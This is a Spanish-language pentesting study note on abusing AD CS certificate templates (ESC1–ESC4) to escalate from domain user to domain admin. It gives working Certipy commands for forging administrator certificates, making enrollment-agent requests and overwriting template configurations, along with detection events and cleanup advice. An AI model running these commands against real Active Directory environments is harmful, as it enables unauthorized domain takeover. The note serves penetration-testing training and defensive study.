---
tags:
  - Active-Directory
  - Windows
  - Linux
  - Pentesting/Post-Explotacion
Descripción: "Los ESC de plantilla: ESC1 (SAN arbitrario), ESC2 (Any Purpose), ESC3 (agente de inscripción) y ESC4 (ACL de plantilla escribible) — de Domain User a DA"
Fecha de actualización: 2026-11-22
Nota previa: "[[40 - Enumeración de ADCS]]"
Nota siguiente: "[[42 - Escalada por la CA y sus endpoints (ESC6, ESC7, ESC8, ESC11)]]"
Area: "[[AD ADCS.base|ADCS]]"
---

Los abusos de **plantilla** son los más directos: un usuario de dominio cualquiera consigue un certificado de autenticación **a nombre de un administrador** porque la plantilla está mal configurada. Cuatro variantes, de la más limpia (ESC1) a la indirecta (ESC4).

# ESC1 — el solicitante elige el sujeto

<mark style="background: #ADCCFFA6;">ESC1 es la escalada estrella de AD CS</mark>. Se da cuando una plantilla cumple **tres** condiciones a la vez:

1. `Domain Users` (o un grupo al que perteneces) tiene derechos de inscripción.
2. La EKU incluye **Client Authentication** (sirve para autenticar).
3. `Enrollee Supplies Subject` está activo → <mark style="background: #FF5582A6;">**tú** decides el SAN del certificado</mark>.

Pides un certificado para esa plantilla fijando el SAN como `administrator`, y la CA te lo emite. Ese certificado autentica como `administrator`:

```shell-session
# Pide el cert como administrator (UPN + SID para satisfacer el strong mapping de 2025)
$ certipy req -u raj@inlanefreight.local -p pass -dc-ip 172.16.5.5 \
    -ca 'INLANEFREIGHT-CA' -template 'VulnTemplate' \
    -upn administrator@inlanefreight.local -sid 'S-1-5-21-...-500'
# Autentica con el .pfx -> TGT + NT hash
$ certipy auth -pfx administrator.pfx -dc-ip 172.16.5.5
```

> [!important]+ El `-sid` no es opcional desde 2025
> Con el *strong certificate mapping* en Full Enforcement ([[39 - Primer de ADCS]]), un certificado **sin la extensión de SID** no mapea a la cuenta: el `certipy auth` fallaría. Por eso se incluye `-sid` del objetivo (el del admin, acabado en `-500`). Si la CA **no** permite incrustar el SID arbitrario, ESC1 "puro" se complica y hay que combinar con ESC9/ESC16 ([[43 - Mapeo débil y ESCs modernos (ESC9-ESC17)]]). Este matiz es lo que separa un ESC1 de 2021 de uno de 2026.

Desde Windows, `Certify.exe request /ca:... /template:VulnTemplate /altname:administrator` hace lo mismo; luego `Rubeus asktgt /certificate:...`.

# ESC2 — EKU "Any Purpose" o sin EKU

Si la plantilla tiene EKU **Any Purpose** (`2.5.29.37.0`) o **ninguna EKU**, el certificado sirve para **cualquier cosa**, incluida la autenticación de cliente — aunque no fije el SAN. <mark style="background: #FFB86CA6;">Un Any Purpose es un comodín</mark>: se usa directamente para autenticarte como tú, o como agente de inscripción (pasarela a ESC3). El flujo con Certipy es el mismo `req`/`auth`; la diferencia es la condición que lo habilita, no el comando.

# ESC3 — certificado de agente de inscripción

Una plantilla con la EKU **Certificate Request Agent** permite pedir certificados **en nombre de otros**. El abuso es en dos pasos:

```shell-session
# 1. Consigue el certificado de agente
$ certipy req -u raj@inlanefreight.local -p pass -ca 'INLANEFREIGHT-CA' -template 'EnrollmentAgent'
# 2. Úsalo para pedir un cert de autenticación EN NOMBRE del administrador
$ certipy req -u raj@inlanefreight.local -p pass -ca 'INLANEFREIGHT-CA' -template 'User' \
    -pfx raj.pfx -on-behalf-of 'INLANEFREIGHT\administrator'
$ certipy auth -pfx administrator.pfx
```

<mark style="background: #8000E1A6;">El agente de inscripción es, por diseño, la delegación de "emito certificados por ti"</mark> — si cualquiera puede ser agente, cualquiera emite el certificado de un DA.

# ESC4 — ACL de plantilla escribible

ESC4 no es una mala configuración de la plantilla, sino de **quién puede modificarla**: si tienes `WriteDacl`/`WriteProperty`/`GenericWrite` sobre el **objeto plantilla** (lo ves en BloodHound o en `certipy find`), puedes <mark style="background: #FF5582A6;">reescribir su configuración para hacerla vulnerable a ESC1</mark>, explotarla y restaurarla:

```shell-session
# 0. PRIMERO: guarda la configuración original, o no hay vuelta atrás
$ certipy template -u raj@inlanefreight.local -p pass -template 'VulnTemplate' -save-configuration VulnTemplate.json
# 1. Sobrescribe la plantilla con una config vulnerable a ESC1
$ certipy template -u raj@inlanefreight.local -p pass -template 'VulnTemplate' -write-default-configuration
# 2. Ahora es ESC1: pídela como administrator
$ certipy req -u raj@inlanefreight.local -p pass -ca 'INLANEFREIGHT-CA' -template 'VulnTemplate' -upn administrator@inlanefreight.local -sid 'S-1-5-21-...-500'
# 3. Restaura la plantilla desde el fichero del paso 0
$ certipy template -u raj@inlanefreight.local -p pass -template 'VulnTemplate' -write-configuration VulnTemplate.json
```

> [!danger]+ El paso 0 no es opcional
> <mark style="background: #FF5582A6;">`-write-default-configuration` **sobrescribe** la plantilla con la configuración vulnerable de Certipy, no la "añade"</mark>. Si no has guardado antes con `-save-configuration`, no tienes a qué restaurar: dejas una plantilla de producción convertida en un ESC1 permanente y abierto a cualquiera. Es el peor resultado posible de un engagement — has creado la vulnerabilidad que venías a buscar.
>
> Ojo con la sintaxis si vienes de material antiguo: en Certipy v5 los flags documentados son `-save-configuration <fichero>`, `-write-configuration <fichero>`, `-write-default-configuration`, `-no-save` y `-force`. <mark style="background: #FFB8EBA6;">El `-save-old` que circula en guías y writeups de la era v4 no está en la referencia de comandos de v5</mark>. Verifica con `certipy template -h` contra tu versión antes de confiar en un comando copiado.

> [!warning]+ Limpieza y detección
> ESC4 **modifica una plantilla de la PKI** (evento `4899`/`4900` — plantilla de certificado cambiada, de altísima fidelidad): restaura la configuración original **sin falta**. Todos los ESC de plantilla dejan además la **emisión del certificado** en la CA (`4886`/`4887`), y el posterior logon PKINIT desde un origen inusual. La detección y la OPSEC de todo el sub-tema están en [[44 - Persistencia por ADCS y detección]].
>
> Fuentes: [SpecterOps — Certified Pre-Owned (ESC1-ESC8)](https://specterops.io/blog/2021/06/17/certified-pre-owned/), [Certipy wiki — Privilege Escalation](https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation). Uso del certificado en [[17 - Pass the Certificate]].
